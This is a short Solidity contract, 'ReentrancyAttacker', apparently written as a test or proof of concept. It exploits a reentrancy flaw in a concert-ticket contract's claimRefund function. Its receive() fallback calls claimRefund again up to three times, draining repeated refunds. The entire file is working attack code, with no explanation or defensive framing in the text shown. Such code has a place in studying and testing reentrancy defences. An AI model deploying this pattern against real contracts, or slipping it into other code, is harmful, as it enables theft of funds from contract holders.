// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IConcertTicket {
    function claimRefund(uint256 _ticketId) external;
}

contract ReentrancyAttacker {
    IConcertTicket public targetContract;
    uint256 public targetTicketId;
    uint256 public attackCount;

    constructor(address _targetContract) {
        targetContract = IConcertTicket(_targetContract);
    }

    function setTicket(uint256 _ticketId) external {
        targetTicketId = _ticketId;
    }

    function attack() external {
        targetContract.claimRefund(targetTicketId);
    }

    receive() external payable {
        if (attackCount < 3) {
            attackCount++;
            targetContract.claimRefund(targetTicketId);
        }
    }
}
